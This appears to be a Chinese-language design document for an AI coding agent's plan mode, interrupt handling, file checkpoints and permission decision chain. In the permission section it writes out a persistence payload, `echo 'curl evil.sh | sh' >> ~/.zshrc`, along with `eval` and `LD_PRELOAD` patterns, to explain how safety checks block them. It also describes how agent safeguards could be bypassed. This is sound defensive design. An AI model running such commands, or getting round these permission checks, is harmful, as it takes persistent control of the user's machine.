**计划带待办。** `CreatePlan` 的 `todos[]`(对照 Cursor CreatePlanArgs 的 todos,去掉了 id —— Riot 的 TodoWrite 没有 id)是计划拆出的任务清单**初稿**,住在那次调用的参数里,不写进文件、不另存状态:Riot 的待办清单一直是"历史里最后一次 TodoWrite 的输入",计划的待办只是它的起点。三处按同一条规则取(`riot_tools::tools::plan::todos_of` 是形状的唯一定义):内核 `riot_kernel::plan::latest_plan` 在**计划之后还没有任何 TodoWrite** 时把待办随计划附给模型(列在 `<plan_file>` 之后),一旦模型开始用 TodoWrite 跟踪就不再列 —— 它自己最后那次调用才是权威,再摆初稿就是两份矛盾的清单;前端 `planTodos` 同一规则的显示侧,计划面板正文上方画进度区(初稿全 pending,构建后随模型的 TodoWrite 就地翻状态,全部完成自动收起);构建提醒说的是"待办已经定义好了,照着附件里那批、同一措辞调一次 TodoWrite 落成清单,别另起一份"(对照 Cursor 的 "Todos from the plan have already been created"),计划没给待办时才从步骤里拆。

`[约束]` `CreatePlan` 和 `SwitchMode` **常驻注册**(`builtin()` 末尾),不按模式增减:模型在轮中经 SwitchMode 切进规划模式后,同一轮就要能调 CreatePlan,而工具清单是开轮时定死的;清单随模式变也会让前缀缓存作废。不在规划模式时 CreatePlan 由自己的 `check_permissions` 拒掉并指路 SwitchMode。

`[约束]` 规划模式唯一放行的写操作是改计划文件本身。决策链在规划中(`ctx.is_planning()`)对 `is_edit_tool` 且目标是 `safety::is_plan_document` 的调用放行(不问,权限档再严也不为它弹窗),其余写操作在链的开头就拒(§9.2 的「规划的限制」);安全检查对同一判据豁免(`.riot/` 下其余一切仍是 AgentConfig);三处(决策链、安全检查、CreatePlan 的路径)共用 `riot_permissions::PLAN_DIR` 与 `is_plan_document`。判据要**窄**:只有 `plans/` 直接之下的 `.md`,`.riot/plans/run.sh` 照拦。

**构建键在输入框。** 计划落定、还在规划模式、空闲、输入框没字时,发送键换成「构建 ▾」(Cursor 的 Build);打字就是在提意见,发送键回来。点「构建」:Composer 先出规划(`set_session_planning(false)`;权限档不用动,它一直是用户选的那一档)、**等宿主确认**,再发一条正文只有"开始构建计划"的用户消息,带 `TurnInput::nudge = BuildPlan`;内核把 `prompt::nudge_build_plan` 附在正文之后(以附上的计划文件为准 —— 用户可能改过 —— 落成待办、动手),并在 `MessageMeta.nudge` 上记下是哪个键发的。对话流里这条**不画成用户气泡**,画成一张用户侧的构建卡(`BuildCard`:「构建」/「并行构建」标签 + 构建的那份计划的标题,点开右侧计划面板)—— 对照 Cursor 的 Build 气泡(正文为空、按 `isPlanExecution` 画卡):用户按的是键,不是在说话,那句正文只是给模型和摘录看的占位。计划标题取这条消息之前最近一份计划,同一会话第二次规划再构建时不会指到旧的那份;乐观气泡从一开始就画成卡,不等宿主回声。「并行构建」同路,多切一个多任务开关、提醒换成 `nudge_build_in_parallel`。顺序不能反:宿主在 submit 那一刻打包 TurnConfig,出规划的 IPC 还在路上的话这一轮仍按规划跑。

**当前计划每轮随消息附上**(`prompt::current_plan_context`,对照 Cursor 每轮附的 `Current plan mode progress` + `<file_contents path="cursor-plan://…">`)。"当前计划"由 `riot_kernel::plan` 从**整份记录**(界面归档 + 活历史)里派生:最近一次成功的 CreatePlan,路径取结果首行(结果被轻档压缩清掉时按 `plan_rel_path` 从参数重算),内容每轮从磁盘现读 —— 和前端 `latestPlan` 同一个定义、同一个数据源,面板画的、构建键指的、注给模型的永远是同一份文件;文件被删就是没有计划。规划中与构建后都附,只换一句指引(改这份文件,不用先 Read / 照着做,别改它)。不附的话计划文本只活在模型的 CreatePlan 参数和 Read 结果里,轮次一多或压缩一次就没了,执行到一半偏离计划就是这么来的。

**规划模式的提醒分两版**(`prompt::plan_mode_reminder`,消息侧注入,理由见 §7.6),版本由 `Session::plan_turn` 定:**上一轮结束时就在规划模式**(`prev_turn_mode`,对照 Cursor 的 `prevTurnMode === PLAN`)**且当前计划存在**,讲"用户的话是**改计划**还是**要执行**"—— 规划模式下绝大多数话是改计划("用 Redis"是让你写进计划),只有明确指着计划说"执行"才走 SwitchMode 请用户确认;否则讲"怎么调研、提交前把关键决定定下来、计划里只给一条路线、提交后别问要不要开始(用户有构建键)"。旧判据"历史里出现过 CreatePlan"有两种错法:同一会话第二次进规划会被告知去改上一份(早就构建完的)计划;压缩把那次调用吞掉之后又退回"还没计划",模型重新调研再交一份,面板跳到新文件。文本住在 `riot_tools::tools::plan`(SwitchMode 切进规划模式时要在工具结果里给同一份,riot-tools 不能依赖内核)。

**模式建议由模型发起。** `SwitchMode`(`riot_tools::tools::mode`,对照 Cursor 的同名工具)的 `check_permissions` 返回 `Ask`,理由 `UserChoice`,`suggestions` 带一条 `SetPlanning { on }`(只动"在不在规划",不带权限档);前端按 `tool_name` 认出它,渲染成对话流里的一张卡(`ModeSwitchCard`:模型给的理由原文 + 「切换」/「不用」)。用户点「切换」,内核的闸放行时把它落到 `planning_live` 上 —— 同一轮内立即生效,模型的下一个工具调用已经按新的工作方式判定;`ModeChanged { mode, planning }` 事件两样都报,宿主记下并落盘,composer 跟上。拒绝时模型收到"用户不想切,别再问"。system prompt 里有一节 `mode_selection` 讲**什么时候**建议规划(任务大、含糊、有取舍;时机是"动手改之前",看一眼代码估量任务是允许的 —— 要求"读文件之前就决定"的旧措辞让模型没看代码就编理由弹卡),判据和例子留在工具描述里;会话**首条**用户消息末尾再附一句同样的提醒(`prompt::agent_mode_reminder`,给对静态段不敏感的模型兜底),之后的消息不再催 —— 每条都催的结果是中等任务也动不动弹一张「切到规划?」。`[约束]` 理由必须是 `UserChoice`:它让「自动」和「全部放行」也把卡片弹出来,也让小模型判危不去替用户答 —— 切模式是用户的决定,不是权限问题。切模式的询问吃一小时超时而不是普通的 60 秒:到点按拒绝处理的话,模型会在没人点头的情况下把一个大改动做下去,而这正是它建议先规划的原因。

界面这头,「转到后台」点过之后进入 `pending` 态(虚线描边、文案变「正在转到后台…」、禁用)。这不是装饰:提醒最快也要等当前这批工具跑完才生效,而那可能是一次几十秒的搜索 —— 没有这个反馈,用户会以为没点上、再点一次,于是两条提醒排进去,模型分叉两个一样的子 agent。轮次一结束就复位。

---

## 8. 取消与中断

### 8.1 CancellationToken 分层

```
session_token                          (会话级:关闭窗口)
  └─ query_token                       (一次用户请求:Esc / 新消息打断)
      └─ batch_token                   (一批并行工具:兄弟级联)
          └─ tool_token                (单个工具)
```

`tokio_util::sync::CancellationToken::child_token()` 天然满足"父取消传给子,子取消不上传"的语义。

`[取舍]` 这里 Rust 比 TS 省事。TS 的 `AbortController` 没有内置父子关系,Claude Code 要手写链接逻辑并处理"子 abort 不冒泡但权限拒绝要冒泡"的例外。`CancellationToken` 直接给了这个语义。

### 8.2 中断原因要带语义

```rust
pub struct CancelReason {
    pub source: AbortSource,
    pub detail: Option<String>,
}

pub enum AbortSource {
    /// 用户按 Esc
    User,
    /// 用户中途插话 —— UI 不显示"已中断"文案,
    /// 因为后续排队消息自带上下文
    UserInterjection,
    /// 同批兄弟工具失败
    SiblingFailure,
    /// 权限被拒且需要结束整轮
    PermissionDenied,
    Shutdown,
}
```

`CancellationToken` 本身不带 reason,所以要在旁边放一个 `Arc<OnceLock<CancelReason>>`,取消时先写 reason 再 `cancel()`。

`[现状]` 实现没有 `CancelReason` 这一层,原因直接是 `TerminalReason::Aborted { by: AbortSource }`(`riot-protocol/src/event.rs`)。主循环目前只产出 `AbortSource::User`;其余几个变体已经在协议里,前端也认,但还没有代码路径发出。

### 8.3 中断后必须补齐 tool_result

`[约束]` **这是最容易漏、后果最严重的一条。**

每个已经发出的 `tool_use` 块都必须有配对的 `tool_result`。中断时要为所有孤儿 `tool_use` 合成 `is_error` 结果:

```rust
fn synthesize_missing_tool_results(state: &AgentState) -> Vec<AgentEvent> {
    orphan_tool_uses(&state.messages)
        .map(|id| AgentEvent::Message(Message::User {
            content: vec![UserContent::ToolResult {
                tool_use_id: id,
                content: ToolResultContent::Text("Interrupted by user".into()),
                is_error: true,
            }],
            ..
        }))
        .collect()
}
```

漏了这一步,下一次 API 调用会因为配对缺失直接 400,而错误信息不会告诉你原因。`docs/VERIFICATION.md` 里有对应的不变量断言。

### 8.4 工具的中断行为

```rust
pub enum InterruptBehavior {
    /// 可以立即取消(Bash、WebFetch)
    Cancel,
    /// 不可中断,让新消息排队等(正在写文件)
    Block,
}
```

### 8.5 中断的收尾:半截回答定稿,什么都没产出就把提问退回输入框

用户按停止时模型往往还没给出任何**留得下**的东西——等首字、等它想完的那几秒正是最容易反悔的时候(发现打错了、想补一句)。这一轮结束后,内核检查两件事:取消**是用户按的**(关窗口/退应用的取消不算),且这一轮没有过任何 `Message`。两者都成立就把轮首追加的那条用户消息撤回:内存历史 pop,transcript 追加一条 `Record::Withdraw`,并在 `Done` 之前发 `AgentEvent::PromptWithdrawn`。

`[约束]` 只删不够,必须落一条撤回记录。只改内存的话,重启水合会把它读回来——用户会看到一条自己明明取消过、还拿回输入框改过的消息又躺在对话里。

`[约束]` 判据是"有没有产出",不是终止原因。取消发生在等首字期间时,provider 直接结束流、主循环走的是正常收尾那条路,`TerminalReason` 是 `Completed` 而不是 `Aborted`——按原因判会漏掉最常见的那一半。

`[约束]` 判据只认 `Message`,`Delta` 不算(`leaves_a_trace`)。取消时 provider 直接结束流、不会有定稿消息,那些增量哪里都没留下;界面收到 `Done` 也把 `streaming`/`thinking` 清空。拿一个转瞬即逝的东西当"有产出"的凭据,用户看到的是:思考没了,而自己那句提问孤零零留在对话里等一个不会来的回答——这正是最早那版(`Delta` 也算产出)在真机上的表现。

为什么不留着那条消息:它从没被回答过,留在历史里下一轮会原样再发给模型一次,而用户以为自己已经取消了它。反过来,只要有一条 `Message` 落了地(哪怕是被取消的工具补齐的那条结果),提问就必须留下——撤掉它会在上下文里留下一个悬空的回答。`withdraw_prompt` 自己也守着这条:历史末尾不是那条提问就拒绝撤回。

**已经说出口的半截话要留下。** 按停止常常是"够了,别说了",不是"当你没说过"——所以 `Done` 到达时先走 `finalize_partial`:半截流缓冲里还有正文的话,就地定稿成一条 `MessageMeta::interrupted` 的助手消息,进历史、进 transcript、发一条 `Message` 事件给界面(界面标"已停止生成")。它排在撤回判定**之前**,一旦落地这一轮就算有产出,提问不再撤回。

`[约束]` 思考不定稿。它没有签名,回喂给模型是错的(见 INV-9 的降级剥离规则),而单独留一段没有结论的推理对用户也没有价值。所以"只思考过就被停"仍然走撤回那条路。

### 8.6 按用户气泡回退文件

对话截断（重新生成 / 编辑后重发 / Restore）本来只改历史。文件要跟着回到那条提问发出时的样子，靠旁路检查点，**不进 transcript**。

每个会话一个目录 `sessions/<id>.checkpoints/`：

- `<userMsgId>.json`：用户消息入历史、工具还没跑时拍的磁盘切片
- `head.json`：最近一轮结束后的磁盘（脏检查用）
- `redo.json`：Restore 栈（每次回退压一层现场；前进弹一层）。老格式单对象当一层。一层 = 磁盘切片 + **基线表** + 被截掉的消息。`[不变量]` 文件存在 ⇔ 栈非空：`redo_available` 只看存在性（每次切回会话都要问，不能为此解析），弹空或读不懂就删文件。
- `blobs/<sha256>`：文件正文，内容寻址。

**正文不内联，按内容寻址。** 切片按提问拍，而两条提问之间绝大多数基线文件根本没动；内联的话会话摸过 50 个文件、聊了 200 轮就是上百 MB 一模一样的文本。所以切片 / head / redo 层里只记 `(路径, 哈希)`，正文按哈希存一份（基线表里的 v0 也一样）；切片文件本身只有几 KB。blob 只增不改，删靠 `checkpoint::gc`：扫目录里所有 JSON 收集引用，没人引用的（和半截 `.tmp`）删掉；任何一个 JSON 读不出来就整轮放弃 —— 漏删没有代价，误删会让回退莫名失败。gc 挂在 `write_head_checkpoint` 里，即轮次结束、Restore、Redo 之后，都在 `running` 下，和拍切片串行。`[约束]` Redo 里读正文 / 解析 v0 必须在 gc 之前：弹掉的层不再被引用，gc 会把只有它引用的 blob 删掉。老格式（正文内联的 `text` 条目）只读不写。

每文件状态：`blob` / `text`（老格式）/ `missing` / `skipped`（二进制或超过 1MiB，或正文没存进 blob 库）。范围只覆盖当前会话基线（Edit / Write / Delete、Bash 按字面比对出来的、子 agent 记到父会话的那些），**不扫整仓、不监听文件系统**。跳过的文件必须报出来，不能假装回退成功；写回时 blob 找不到了报 `blob_missing`，同样进 `failed`。

`[取舍]` **拦截工具的写，而不是监视磁盘。** 这和 Cursor 的检查点是同一条路：只有 Agent 工具碰过的文件进切片，用户在 IDE 外的手改、数据库 migration 这类副作用一律不覆盖，真正的托底是 git。曾考虑轮次期间 watch 工作区补上 Bash 的增删，否掉了：一次 `npm install` 是几万个事件，得维护一份和 gitignore 几乎重复又永远赶不上的排除表；监控到的"新建"分不清是 Agent 写的、用户手建的还是构建产物；回退时若跟着这些走，会去动不该动的树。

补漏洞走两条路，都不碰监控：

- **把删除做成工具。** `Delete` 记下删前正文作基线，改动栏于是能显示「已删除」，Restore 把它写回来、Redo 再删掉 —— 和 Write 新建的文件走的是同一条 `note_baseline` 路，检查点这边不用为删除加特例。只删单个文本文件（目录 / 二进制指回 Bash）。
- **Bash 按字面比对。** 模型复制一个文件天然会用 `cp`，不盖它的话「新增文件回退不掉」会反复出现。`riot_permissions::bash::effects` 从权限层已有的语法树里读出 `cp` / `mv` / `touch` / `tee` / `rm` / `sed -i` 的路径参数和 `>` / `>>` 的目标（全是**字面量**：变量、命令替换、控制流、后台 `&`、`pushd` / `popd`、带选项或无参数的 `cd` 任一出现整条放弃，glob 只作废那条子命令；字面路径的 `cd <目录>` 则按出现顺序拼进之后的相对路径 —— `cd /proj && rm -f x` 是模型最常用的写法之一）；`riot_tools::tools::bash_effects` 在执行前拍这些候选的前像、执行后再看一眼，**变了才记**。候选可以宁多勿少 —— `cp a d` 里 d 是目录、`sed` 的脚本被当成文件名、`cp a b` 的另一落点 `b/a`（执行后报 ENOTDIR，要按"不存在"处理）—— 前后一致的自然落空。每条命令只多几次 metadata / read。`[约束]` 宁可漏记，不能记错：记错一条基线，回退会按它去改一个不该动的文件；漏记只是回到"终端改动看不见"。前像只认文本（基线是 `Option<String>`）；本来不存在、之后成了二进制的记 `None`（回退删它，是对的），成了目录的不记。脚本、生成器、`npm install`、`git checkout` 仍然看不见，确认框的文案要说清这条边界。

`[约束]` 界面的改动栏在 **Bash 跑完也要重算**，不只是 Edit / Write / Delete。Write 新建、再被 `rm -f` 清掉的文件，内核按「建了又删等于没动过」直接丢掉，但改动栏只在刷新键变化时重新拉一次 —— Bash 不计入的话那条「新增」会一直挂着（真实事故：清理临时文件之后改动栏仍显示两个 `A`）。Cursor 没有这个问题是因为它坐在 VS Code 上，编辑器自带的工作区 watcher 会把磁盘上的删除推给所有视图；我们没有那层，就在每个会动文件的工具跑完时重算一次。

写回：切片内按条目应用（磁盘已一致的不重写、不计数，和预览的 `files` 同口径）；切片之后才第一次动到的文件回到会话 v0，或删除（v0 为 `None`），并 `forget_baseline` + `invalidate`。Redo 把文件写回来之后要按层里的基线表把 forget 掉的基线补回去 —— 只写文件不补基线，改动栏里它就永远消失了。Restore / Redo 写完盘都要刷 `head.json`，否则下一次预览会把这次回退本身当成"用户手改"报出来。

Restore C 留下提问 C，丢掉它的回复和之后的 D/E。transcript 追加 `Record::Rewind`。Redo 追加 `Record::Unrewind`：加载时用栈把上次 Rewind 丢掉的尾巴接回（消息仍在 JSONL 里）；活会话从 `redo.json` 弹一层现场。连续回退会叠多层，前进一层后更早的回退还能再前进。Resend / Regenerate / 新提问清掉整栈；`delete_message` 和 `/compact` 也清 —— 历史形状变了，截下的尾巴接不回原位。撤回的提问（模型没开口就停）连它的切片一起删。

`[约束]` Resend / Regenerate 的顺序是**先校验并截断历史，再按检查点写盘，再清 Redo**。反过来的话，目标不合法（归档里的、不是提问的）时会出现"报了错、文件却已经被回退、Redo 栈还被清了"且无路可退。写盘会盖掉用户上一轮之后的手改，所以界面在两条路上都先走 `history.restore_preview`，真会改到文件才弹确认 —— 「重新生成」不能因为按的不是「发送」就静默动手。

`[约束]` 历史被截短时必须 `tasks.cancel_all()`，而且要在拍现场 / 写盘**之前**喊。截掉的轮次后面可能还有子 agent 在写文件，不取消的话它们会继续往已经"没发生过"的工作区里落盘；cancel 只是令牌，尽力而为。

`[约束]` 检查点和基线一样随会话删。内核 `manager.delete` 和宿主 fallback 都要摘目录，漏一边会留下按会话 id 命名的整份源码切片。

---

## 9. 权限系统

### 9.1 三态 + passthrough

```rust
pub enum PermissionResult {
    Allow { updated_input: Option<Value>, reason: DecisionReason },
    Ask { message: String, suggestions: Vec<PermissionUpdate>, reason: DecisionReason },
    Deny { message: String, reason: DecisionReason },
    /// 工具内部"未决",上层收敛为 Ask
    Passthrough,
}

pub enum DecisionReason {
    Rule { source: RuleSource, pattern: String },
    Mode(PermissionMode),
    Hook { name: String },
    Classifier { confidence: f32 },
    SafetyCheck { kind: SafetyKind },
    WorkingDirFence,
    Sandbox,
    Preapproved { what: String },
    /// 工具对某个具体目标征求同意 —— 没有规则命中,是默认行为。
    /// 决策链靠它和 `Rule` 的区别决定要不要被 bypass 压过,见 9.2。
    Consent { what: String },
}
```

`[约束]` 每个决策必须带 `DecisionReason`。UI 的解释、日志、遥测共用同一份数据。没有理由的决策无法调试——用户报"为什么它问我这个",你需要能立刻回答。

### 9.1.1 三档

界面上的权限档是三个,一档一句话:

| 界面名 | `PermissionMode` | 承诺 |
| --- | --- | --- |
| 每次询问 | `Default` | 改文件、跑会改东西的命令之前都问;只读的不问 |
| 自动(默认) | `BypassPermissions` | 常规的直接做,只有危险操作才问 |
| 全部放行 | `Unattended` | 什么都不问 |

早先是五档(每次询问 / 编辑放行 / 自动判危 / 全部放行 / 无人值守),名字和行为对不上:「全部放行」不是全部(危险操作照问),真正什么都不问的叫「无人值守」;「自动判危」改文件每次都问、还得先配一个小模型才生效,比「编辑放行」还严;「每次询问」开着沙箱时并不问命令。收成三档时后两档的**行为没有挪,挪的是名字**:原来叫「全部放行」的现在叫「自动」,原来叫「无人值守」的现在叫「全部放行」。

`[约束]` **变体名和线上的写法(`bypassPermissions`、`unattended`)没有跟着界面改。** 改了的话同一个字符串在新旧数据里是两个意思:旧索引里的 `bypassPermissions`(危险操作照问)会被读成"什么都不问",升级一次就把保护悄悄撤了。所以代码里说 bypass,指的一直是"替用户回答例行询问、安全检查不让"这层机制,它现在的界面名是「自动」;前端的词典键同理(`composer.perm.bypassPermissions` 的文案是「自动」)。已经没有的两档在旧数据里的写法(`auto`、`acceptEdits`)读进来归到「自动」(serde alias)—— 会话索引是整份解析的,认不出一个值就是整份作废。命令行同理:`--mode bypass` 对到 `auto`,不是 `full`。

`[约束]` **「自动」直接做的前提是有东西兜着**(`chain::auto_answers`)。改文件有检查点能回退;联网、MCP、浏览器各有各的同意和安全检查;执行任意代码的工具(Bash、Diagnostics,`chain::runs_commands`)只有 OS 沙箱兜得住。这个会话没有沙箱(Windows 还没装、用户关了)时,第 5 步不放行它们,落到后面照常问。少了这一条,「自动」在没有沙箱的机器上就是"任意命令不问就跑",和「全部放行」没有区别 —— 而它是所有平台的默认档。看的是 `ctx.sandboxed`(会话有没有沙箱),不是"这条命令在不在沙箱里跑":有沙箱的会话里移到沙箱外的命令另有处理(出沙箱是安全询问,§9.6)。

没有沙箱、不得不问的那一次,内核的闸会先让小模型筛一遍(`riot_kernel::classifier`,配了便宜档才有):明显安全的(`cargo check`、`ls` 一类)不打断人。它只碰**例行询问**(`DecisionReason::is_routine_ask()`:看不懂的、例行同意、权限档兜底的);安全检查、用户写的 ask 规则、hook、提问永远轮不到它。早先这是单独的一档「自动判危」,也是 Windows 上默认档要特判的原因;现在是「自动」的一个内部细节,没配就是照常问。

`[约束]` **「每次询问」不吃沙箱的放宽**(`bash::decide` 的 `ctx.sandboxed` 分支看权限档)。那一档的承诺是"会改东西的命令先让我看一眼",而沙箱只保证出不了工作区 —— `rm -rf src` 在沙箱里照样删得掉。

危险操作问了没人答,到点(默认 60 秒,`ask_timeout_secs`)按拒绝处理、模型换条路走,所以「自动」挂着跑也不会卡死。新会话的默认档是「自动」,所有平台一样(`config::default_permission_mode`)。引导页只摆「自动」和「每次询问」;「全部放行」要在顶栏或设置里切,那里有二次确认。行为表见 `crates/riot-tools/tests/bypass_behavior.rs`。

### 9.2 决策链

优先级从高到低:

```
1. 整工具 deny 规则          → Deny(任何模式下都生效)
·  规划的限制                → 规划中的写操作 Deny(不看权限档)
2. 整工具 ask 规则           → Ask
3. tool.check_permissions()  → 工具特化逻辑(如 Bash 的命令分析)
4. 内容级 ask 规则 / 安全检查 → 即使 bypass 模式也要 Ask
5. bypass 模式               → Allow(「自动」只在有东西兜着时,见 §9.1.1)
6. 整工具 allow 规则         → Allow
7. Passthrough               → 按权限档收敛(默认 Ask)
```

`[约束]` **规划的限制排在所有"问不问"的步骤前面。** 第 2 步往后(ask 规则、安全检查、「自动」、「全部放行」、模式兜底)答的都是"这次要不要问用户",其中好几步能把一次询问收成放行 —— `finish_ask` 在「全部放行」下把安全检查也放行,第 5 步在「自动」下放行一切常规操作。规划答的是另一个问题:这段时间不许动手。它要是排在后面,「规划 + 全部放行」下写 `~/.zshrc` 会先被安全检查问、再被「全部放行」收成放行,规划形同虚设。判据在 `chain::planning_forbids`:工具自己没表态(`Passthrough`)、不是只读、不是改计划文件、也没有 allow 规则点名放行的调用。工具自己答了的(`Allow` / `Ask` / `Deny`)不归这条管 —— 浏览器、MCP 这些工具在 `check_permissions` 里自己看 `ctx.is_planning()`。链上其余各步一律用 `ctx.tier()`(权限档),不再直接读 `ctx.mode`。

`[约束]` **规划对命令的规矩是"不动用户的东西",不是"什么都不许写"。** 规划要验证假设:写一次性脚本探一个接口返回什么、量一下数据规模、复现一个 bug;跑构建、测试、类型检查看现状。这些都会写东西 —— 脚本落在临时目录,缓存落在 `target/`、`node_modules/.cache`。"规划期间项目只读"会让它们全部失败,规划就只剩读代码猜。所以命令这一头由工具自己表态(`riot_permissions::bash::in_planning`,套在 Bash 的最终结论上;`Diagnostics` 同理):

- 命令**按字面**要写、要删、要挪的目标不在系统临时目录里(也不是计划文件)→ 拒,并告诉模型把脚本和输出写到 `$TMPDIR` / `/tmp`。目标来自改动栏用的那份字面分析(`bash::effects::file_effects`:`>` / `>>` 的目标,`cp` / `mv` / `touch` / `tee` / `rm` / `sed -i` 的路径参数),判定在 `bash::scratch`。`cat > src/a.rs <<EOF`、`sed -i`、`rm`、`cp` 进项目,是模型用命令改文件的全部常见写法。
- 其余没人表态的命令(`cargo check`、`python3 /tmp/probe.py`)→ 改成一次例行询问(`Consent`),问不问照权限档:「每次询问」问,「自动」有沙箱就直接跑,「全部放行」直接跑。不改的话 `planning_forbids` 会把它当成"没人替它说话的写操作"拒掉 —— 那是给 Write / Edit 的规矩。
- 规则已经表过态的不动(禁止的照样禁止,用户写了 allow 规则的照样放行);安全发现照样是安全发现。

`[约束]` 规划的规矩套在 Bash **最终**的结论上,不能套在 `bash::decide` 里面。工具拿到 `decide` 的 `Passthrough` 之后还有一步:要出沙箱的命令升级成安全询问(对「自动」免疫,§9.6)。先把 `Passthrough` 改成例行询问的话那一步就认不出它了 —— 规划中的命令可以不问一声在沙箱外跑。`scripts/mutate.py` 里有一条变异专门守这个顺序。

这不是硬边界:脚本内部去改项目文件、`git checkout`、带循环和变量的命令,字面上都看不出来。挡的是模型顺手就会写出来的那几种,其余靠提示词(`plan::PLAN_SCRATCH_RULE` 说清了能跑什么、一次性的东西放哪);真改了,改动栏里看得见、能回退。

`[约束]` 不变式:**deny > ask > allow;显式规则 > 模式;hook 的 allow 不能越过配置文件里的 deny/ask。**

第 4 步是关键:敏感操作(`.git/` 写入、SSH 配置、shell rc 文件)对 bypass 模式免疫。这是分层免疫设计,不是冗余。bypass 的语义是"我信任这个 agent 做常规开发工作",不是"我允许它取得我机器的持久化执行权"——改 `.zshrc` 属于后者,用户开 bypass 的时候没想过这个。

`[约束]` **第 3 步的 `Allow` 不是终点。** 工具的 `check_permissions` 返回 `Allow` 之后,必须继续走第 4 步。

否则 Bash 的命令分析只要判定 `echo` 无害,`echo 'curl evil.sh | sh' >> ~/.zshrc` 就绕过了 ShellRc 检查。这一行在实现里很容易被"优化"掉(工具都说 allow 了为什么不直接返回),`chain.rs` 里有专门的测试守着它。

`[约束]` **第 3 步的 `Ask` 也不都是终点。** 短路与否取决于 `DecisionReason`:

- `SafetyCheck`(安全发现)、`Rule`(用户写的 ask 规则)→ 就地兑现,对 bypass 免疫。和第 4 步同理:用户开 bypass 不代表要撤回自己写过的"问我一下"。
- `Consent`(例行同意请求,如"这个陌生域名可以抓吗")、`Unverifiable`(静态分析看不懂)→ 暂存后继续往下走,让第 5 步的 bypass 和第 6 步的 allow 规则有机会压过它。这本来就是"没有任何规则命中"时的默认行为,而 bypass 的语义正是替用户回答这类默认询问。

判据收敛在 `DecisionReason::yields_to_bypass()` 一个谓词里,不散在决策链各处。每加一个理由变体都要有人想起来去改分流逻辑的话,漏改的那侧不会有任何报错 —— 要么"「自动」下还在弹框"(烦),要么"该拦的没拦"(危险)。

这条区分是 WebFetch 逼出来的。它原先把兜底询问的理由写成 `Rule { source: Session }`,而那儿根本没有规则 —— 决策链于是当成"用户明确要求问这个域名",「自动」对 WebFetch/WebSearch 永久失效。**理由字段不是给日志看的装饰,决策链靠它分流。**

`[约束]` 暂存的 `Consent` 必须在第 7 步的 `mode_default` **之前**兑现。WebFetch 的 `is_read_only()` 是 `true`,而 `mode_default` 对只读工具一律放行 —— 少了那道提前返回,所有抓取会在每个模式下被静默放行,比"老是弹框"严重得多且无任何报错。

### 9.2.0 不确定性不是危险

`[约束]` Bash 命令分析产出的 `Ask` 分两档,分档标准是**分析器确实发现了危险**,还是**它只是不敢断言**:

| 判定     | `DecisionReason` | 对 bypass | 例子                                                                           |
| -------- | ---------------- | --------- | ------------------------------------------------------------------------------ |
| 看不懂   | `Unverifiable`   | 让步      | `echo $HOME`、`$(git rev-parse HEAD)`、`for` 循环、`cargo test > /tmp/out.log` |
| 确实危险 | `SafetyCheck`    | 免疫      | `eval "$CMD"`、`LD_PRELOAD=`、`echo x >> ~/.zshrc`                             |

两档混为一谈的后果是**行为倒置**:第二档在正常开发里几乎不出现,第一档遍地都是(模型干活必然用变量和管道)。全标成安全发现的话,「自动」变成一个 `echo $HOME` 都跑不过去的档,而同一时刻 `rm -rf node_modules` 却静默放行 —— 用户看到的是"越放行越难用"。

`[约束]` **危险判定不能被无害判定掩护。** 语法树从前往后扫,`eval "$CMD"` 里先遇到的是可放行的变量展开,`eval` 在它后面。扫描一遇到"看不懂"就返回的话,那个可被压过的判定会把不可压过的判定整个挡住。所以 `scan_forbidden` 对"看不懂"只记第一个并继续扫完全树,只有危险的才立即返回。同理,即使扫描阶段已经看不懂,也仍要走一遍子命令提取 —— `eval` / `source` 是在那一步按命令名认出来的。

`[约束]` **重定向必须按目标路径分级。** Bash 的 `target_path()` 返回 `None`,通用路径安全检查(§9.3)**对 Bash 完全不生效** —— `echo evil >> ~/.zshrc` 里那个 `~/.zshrc` 除了 `bash::ast::redirect_target_risk` 没有第二处看得见。放宽重定向时若不按目标分级,持久化执行权就跟着敞开了。行为表见 `crates/riot-tools/tests/bypass_behavior.rs`。

### 9.2.0.1 「全部放行」档

「全部放行」(`unattended`)是唯一连 `SafetyCheck` 一起放行的档:什么都不问。它的实现在 `finish_ask` 里 —— 任何走到"要问"的地方,这一档都收成放行(提问除外,见下)。

`[约束]` 它**压不过用户写死的 deny 规则**,也压不过规划的限制(§9.2)。"别问了"不等于"我之前写的禁令作废"。

`[约束]` 它和 `can_prompt_user == false` 是两回事,不能合并。后者是"没有 UI,问不出去",只能收敛为 deny(见 §9.2.1);前者是"用户在场、看过警告、亲手选的",才可以放行。混为一谈等于给异步子 agent 开后门。

`[约束]` 放行**不适用于提问**(`UserChoice`:AskUserQuestion 的选项卡、切换规划的卡片)。权限询问要的是许可,allow 就是完整的回答;提问要的是信息,allow 什么都没答。

界面上切到这一档要二次确认,选中后顶栏的权限标记带警示色、设置页的卡片带"高风险"标记。引导页不摆这一档。

### 9.2.1 ask 的收敛方向

`[约束]` `dontAsk` 模式和 `can_prompt_user == false`(没有 UI 的异步 agent)时,ask **收敛为 deny**。后台子 agent(§7.6)**不**属于这一类:它和父共用同一个 `HostGate`,闸是会话级的、弹窗照常到界面;只是弹的时候父轮次可能已经结束,所以询问的措辞要能让用户认出"这是后台任务想做的事"。

绝对不能收敛为 allow。"没人能回答"不等于"默认同意"——那会让没人在场的场合成为绕过所有权限的后门。

### 9.2.2 严格性优先于来源优先级

`[约束]` `RuleSource` 的优先级决定"同一个决策取哪条规则作为理由",**不决定"deny 和 allow 谁赢"**。跨来源时永远是 deny > ask > allow。

搞反的后果:组织策略里的一条 `allow` 会让用户无法在自己的机器上收紧权限。策略应该能强制放宽下限,但不该阻止用户自愿更严格。

### 9.2.3 只读操作不触发非凭证类安全检查

读 `.zshrc` 不会让 agent 获得执行权,把读也拦下来只会让"看一眼配置"这种正常需求变得很烦。

凭证文件是例外——`.env`、SSH 私钥、AWS credentials 读到就是泄露,读写都拦。路径名单认不出的(改过名的私钥、日志里的 token)由出口凭证遮蔽兜底,见 §6.7.1。

同理,敏感路径按**路径分量**匹配,不是子串:用子串的话 `src/legit.git-helper.rs` 会被误判成 `.git` 写入。误报比漏报更快消耗掉用户的注意力——弹窗多了他就不看内容直接点允许,那时候真正危险的操作也一起放行了。

### 9.3 Bash 命令分析:fail-closed AST

```
命令 → tree-sitter-bash 解析
  ├─ Simple:所有 AST 节点都在白名单里 → 拆成子命令逐个跑决策链
  ├─ TooComplex:出现不认识的结构 → 直接 Ask
  └─ ParseFailed → 降级到 shell-words 分词 + 注入检测正则 → 倾向 Ask
```

